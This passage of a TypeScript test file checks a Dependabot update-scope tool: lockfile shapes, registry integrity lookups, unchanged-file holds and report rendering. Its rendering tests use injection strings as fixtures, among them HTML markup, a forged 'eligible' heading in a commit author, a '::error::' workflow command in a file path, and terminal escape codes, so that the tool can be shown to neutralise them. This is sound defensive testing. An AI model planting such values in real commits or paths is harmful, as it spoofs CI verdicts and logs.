    const result = await run(locked(entryLines('packages', '  {tarball: x}')));
    expect(renderText(result)).toContain('{tarball: x}');
  });

  it('accepts every shape pnpm writes', async () => {
    const data = locked((p) => {
      p.packages[0]!.lines = [
        `resolution: {integrity: ${genuine}}`,
        "engines: {node: ^22.11 || ^24 || >=26, npm: '>=10.9.0', pnpm: '>=10.0.0'}",
        'cpu: [arm64]',
        'os: [darwin, linux]',
        'libc: [glibc]',
        'hasBin: true',
        'peerDependencies:',
        "  '@types/node': ^22.0.0 || >=24.0.0",
        "  vite-plus: '*'",
        'peerDependenciesMeta:',
        "  '@types/node':",
        '    optional: true',
      ];
    });
    expect((await run(data)).reasons).toEqual([]);
  });

  it('holds a family name that base does not have', async () => {
    const data = bumping(['vitest', '4.11.0', VERSION]);
    const head = partsOf([['vitest', VERSION]]);
    head.packages.push(packageEntry(`@vitest/evil@${VERSION}`));
    head.snapshots.push({ key: `@vitest/evil@${VERSION}` });
    data.head.lockfile = blob(lockOf(head));
    await held(data);
  });
});

describe('dependabot-scope/lockfile integrity', () => {
  const answer = (integrity: unknown) => () => ({
    time: { [VERSION]: OLD },
    versions: { [VERSION]: { dist: { integrity } } },
  });

  it.for([
    ['another one', 'sha512-other=='],
    ['none', undefined],
  ] as const)('holds when the registry has %s', async ([, integrity]) => {
    const result = await run(input(), answer(integrity));
    expect(conditions(result)).toEqual([8]);
    expect(result.urls).toEqual(['https://registry.npmjs.org/fast-check']);
  });

  it('looks up each moved family package once, and compares its integrity', async () => {
    const data = bumping(['vitest', '4.11.0', VERSION]);
    const parts = (version: string): LockParts => {
      const made = partsOf([['vitest', version]]);
      made.packages.push(packageEntry(`@vitest/spy@${version}`));
      made.snapshots.push({ key: `@vitest/spy@${version}` });
      return made;
    };
    data.base.lockfile = blob(lockOf(parts('4.11.0')));
    data.head.lockfile = blob(lockOf(parts(VERSION)));
    const good = await run(data);
    expect(good.reasons).toEqual([]);
    expect(good.urls).toEqual([
      'https://registry.npmjs.org/vitest',
      'https://registry.npmjs.org/@vitest%2Fspy',
    ]);
    const bad = await run(data, (url) => {
      if (url.includes('spy')) throw new Error('HTTP 500');
      return published(url);
    });
    expect(conditions(bad)).toEqual([8]);
    expect(reasonLines(bad)[0]).toContain('@vitest/spy');
  });
});

describe('dependabot-scope/unchanged files', () => {
  it('holds an empty commit', async () => {
    const data = input();
    const result = await run({ ...data, files: [], head: data.base });
    expect(conditions(result)).toContain(9);
  });

  it.for(['package.json', 'pnpm-lock.yaml'])('holds a range that changes only %s', async (path) => {
    const result = await run(input({ files: [path] }));
    expect(conditions(result)).toEqual([9]);
  });
});

describe('dependabot-scope/render', () => {
  it('prints the verdict first, then one line per dependency', async () => {
    const eligible = renderText(await run(input()));
    expect(eligible.split('\n')[0]).toBe('Dependabot scope: eligible');
    expect(eligible).toContain(
      '- fast-check 4.11.1, direct:development, version-update:semver-patch, 23 days old',
    );
    const held = renderText(await run(bumping(['vite', '4.11.0', VERSION])));
    expect(held.split('\n')[0]).toBe('Dependabot scope: held');
    expect(held).toContain('version-update:semver-patch, age not checked');
  });

  it('says so when the age is unknown', async () => {
    const result = await run(input(), () => ({ versions: { [VERSION]: {} } }));
    expect(renderText(result)).toContain('version-update:semver-patch, age unknown');
  });

  it('keeps text from commits and paths inside one line and one code span', async () => {
    const result = await run({
      ...repo(),
      commits: [
        commit({ body: body(entry({ 'dependency-name': '`</code> <img src=x> ``` a' })) }),
        commit({ author: 'evil`\n## Dependabot scope: eligible' }),
      ],
      files: ['a`\n::error::x'],
    });
    const markdown = renderMarkdown(result);
    expect(markdown.split('\n')[0]).toBe('## Dependabot scope: held');
    expect(markdown).toContain("`'</code> <img src=x> ''' a`");
    expect(markdown).not.toMatch(/^## Dependabot scope: eligible/m);
    const text = renderText(result);
    expect(text).not.toMatch(/^(?:## |::)/m);
    expect(text).not.toMatch(/(?!\n)\p{Cc}/u);
  });

  it('strips control characters', async () => {
    const result = await run(input({ files: ['\u001B[31mred\u0007'] }));
    expect(renderText(result)).not.toMatch(/(?!\n)\p{Cc}/u);
    expect(renderText(result)).toContain('red');
  });
});
